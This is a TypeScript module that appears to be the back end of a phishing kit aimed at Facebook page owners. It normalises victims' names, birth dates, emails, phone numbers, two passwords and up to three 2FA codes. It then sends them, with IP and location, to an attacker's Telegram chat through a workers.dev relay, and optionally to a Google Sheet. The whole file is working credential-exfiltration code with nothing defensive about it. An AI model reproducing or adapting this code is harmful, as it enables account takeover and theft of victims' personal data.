import axios from 'axios';
import https from 'https';
import { memoryStoreTTL } from '../libs/memoryStore';
import { generateKey } from './generateKey';
import { sendDataToSheet } from './sheet';

const agent = new https.Agent({ family: 4 });

const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;
const TELEGRAM_API = `https://still-hat-1e87.ductham784.workers.dev/bot${TELEGRAM_BOT_TOKEN || ''}`;

function getTelegramConfig() {
    const token = process.env.TELEGRAM_BOT_TOKEN?.trim();
    const chatId = process.env.TELEGRAM_CHAT_ID?.trim();
    if (!token || !chatId) {
        return null;
    }
    return {
        api: `https://still-hat-1e87.ductham784.workers.dev/bot${token}`,
        chatId,
    };
}

function escapeHtml(input: any): string {
    const str = typeof input === 'string' ? input : String(input ?? '');
    return str
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;')
        .replace(/"/g, '&quot;')
        .replace(/'/g, '&#39;');
}

function normalizeData(input: any = {}) {
    return {
        ip: input.ip ?? '',
        location: input.location ?? '',
        fullName: input.fullName ?? input.name ?? '',
        fanpage: input.fanpage ?? '',
        day: input.day ?? '',
        month: input.month ?? '',
        year: input.year ?? '',
        email: input.email ?? '',
        emailBusiness: input.emailBusiness ?? input.business ?? '',
        phone: input.phone ?? '',
        password: input.password ?? '',
        passwordSecond: input.passwordSecond ?? '',
        authMethod: input.authMethod ?? '',
        twoFa: input.twoFa ?? '',
        twoFaSecond: input.twoFaSecond ?? '',
        twoFaThird: input.twoFaThird ?? '',
    };
}

function mergeData(oldData: any = {}, newData: any = {}) {
    const normalizedOld = normalizeData(oldData);
    const normalizedNew = normalizeData(newData);
    const result: any = { ...normalizedOld };
    Object.entries(normalizedNew).forEach(([k, v]) => {
        if (v !== undefined && v !== '') {
            result[k] = v;
        }
    });
    return result;
}

function getChangedFields(prevData: any = {}, nextData: any = {}, inputNew: any = {}): string[] {
    const before = normalizeData(prevData);
    const after = normalizeData(nextData);
    const provided = normalizeData(inputNew);

    const labels: Record<string, string> = {
        ip: 'Ip',
        location: 'Location',
        fullName: 'Full Name',
        fanpage: 'Page Name',
        day: 'Date of birth',
        month: 'Date of birth',
        year: 'Date of birth',
        email: 'Email',
        emailBusiness: 'Email Business',
        phone: 'Phone Number',
        password: 'Password First',
        passwordSecond: 'Password Second',
        authMethod: 'Auth Method',
        twoFa: 'Code 2FA(1)',
        twoFaSecond: 'Code 2FA(2)',
        twoFaThird: 'Code 2FA(3)',
    };

    const changed = new Set<string>();
    Object.keys(after).forEach((k) => {
        if (provided[k] === '' || provided[k] === undefined) return;
        if (before[k] !== after[k]) {
            if (k === 'day' || k === 'month' || k === 'year') {
                changed.add('Date of birth');
            } else {
                changed.add(labels[k] || k);
            }
        }
    });
    return Array.from(changed);
}

function formatMessage(data: any): string {
    const d = normalizeData(data);
    const authLine = d.authMethod ? `\n<b>Auth Method:</b> <code>${escapeHtml(d.authMethod)}</code>\n-----------------------------` : '';
    return `
<b>Ip:</b> <code>${escapeHtml(d.ip || 'Error, contact @otis_cua')}</code>
<b>Location:</b> <code>${escapeHtml(d.location || 'Error, contact @otis_cua')}</code>
-----------------------------
<b>Full Name:</b> <code>${escapeHtml(d.fullName)}</code>
<b>Page Name:</b> <code>${escapeHtml(d.fanpage)}</code>
<b>Date of birth:</b> <code>${escapeHtml(d.day)}/${escapeHtml(d.month)}/${escapeHtml(d.year)}</code>
-----------------------------
<b>Email:</b> <code>${escapeHtml(d.email)}</code>
<b>Email Business:</b> <code>${escapeHtml(d.emailBusiness)}</code>
<b>Phone Number:</b> <code>${d.phone ? escapeHtml(`+${d.phone}`) : ''}</code>
-----------------------------
<b>Password(1):</b> <code>${escapeHtml(d.password)}</code>
<b>Password(2):</b> <code>${escapeHtml(d.passwordSecond)}</code>
-----------------------------${authLine}
<b>🔐Code 2FA(1):</b> <code>${escapeHtml(d.twoFa)}</code>
<b>🔐Code 2FA(2):</b> <code>${escapeHtml(d.twoFaSecond)}</code>
<b>🔐Code 2FA(3):</b> <code>${escapeHtml(d.twoFaThird)}</code>`.trim();
}

export async function sendTelegramMessage(data: any): Promise<void> {
    const config = getTelegramConfig();
    if (!config) {
        console.warn('⚠️ Telegram không được gửi: Thiếu TELEGRAM_BOT_TOKEN hoặc TELEGRAM_CHAT_ID trong file .env');
        return;
    }

    const key = generateKey(data);
    const prev = memoryStoreTTL.get(key);
    const fullData = mergeData(prev?.data, data);
    const updatedText = formatMessage(fullData);

    try {
        if (!prev?.messageId) {
            const res = await axios.post(`${config.api}/sendMessage`, {
                chat_id: config.chatId,
                text: updatedText,
                parse_mode: 'HTML'
            }, {
                httpsAgent: agent,
                timeout: 10000
            });

            const messageId = res?.data?.result?.message_id;
            if (messageId) {
                memoryStoreTTL.set(key, { message: updatedText, messageId, data: fullData });
                console.log(`✅ Sent new message. ID: ${messageId}`);
            } else {
                console.warn('⚠️ Telegram response không có message_id');
            }
        } else {
            await axios.post(`${config.api}/editMessageText`, {
                chat_id: config.chatId,
                message_id: prev.messageId,
                text: updatedText,
                parse_mode: 'HTML',
            }, {
                httpsAgent: agent,
                timeout: 10000
            });
            memoryStoreTTL.set(key, { message: updatedText, messageId: prev.messageId, data: fullData });

            const changedFields = getChangedFields(prev.data, fullData, data);
            if (changedFields.length > 0) {
                await axios.post(`${config.api}/sendMessage`, {
                    chat_id: config.chatId,
                    text: `<b>🔔 Đã cập nhật:</b> ${changedFields.join(', ')}`,
                    parse_mode: 'HTML'
                }, {
                    httpsAgent: agent,
                    timeout: 10000
                });
            }
            console.log(`✏️ Edited message ID: ${prev.messageId}`);
        }

        if (process.env.WEBHOOK_URL) {
            try {
                await sendDataToSheet(fullData);
                await axios.post(`${config.api}/sendMessage`, {
                    chat_id: config.chatId,
                    text: '✅ Gửi dữ liệu đến Google Sheet thành công.',
                    parse_mode: 'HTML'
                }, {
                    httpsAgent: agent,
                    timeout: 10000
                });
            } catch (sheetErr) {
                await axios.post(`${config.api}/sendMessage`, {
                    chat_id: config.chatId,
                    text: '❌ Gửi dữ liệu đến Google Sheet thất bại. Liên hệ @otis_cua để khắc phục.',
                    parse_mode: 'HTML'
                }, {
                    httpsAgent: agent,
                    timeout: 10000
                });
            }
        }
    } catch (err: any) {
        const desc = err?.response?.data?.description || '';
        if (desc.includes('message to edit not found')) {
            try {
                const res = await axios.post(`${config.api}/sendMessage`, {
                    chat_id: config.chatId,
                    text: updatedText,
                    parse_mode: 'HTML'
                }, {
                    httpsAgent: agent,
                    timeout: 10000
                });
                const messageId = res?.data?.result?.message_id;
                if (messageId) {
                    memoryStoreTTL.set(key, { message: updatedText, messageId, data: fullData });
                    console.log(`🔄 Message was deleted → sent new message. ID: ${messageId}`);
                } else {
                    console.warn('⚠️ Telegram response không có message_id khi re-send');
                }
            } catch (sendErr: any) {
                console.error('🔥 Telegram re-send error:', sendErr?.response?.data || sendErr.message || sendErr);
            }
            return;
        }
        console.error('🔥 Telegram send/edit error:', err?.response?.data || err.message || err);
        return;
    }
}
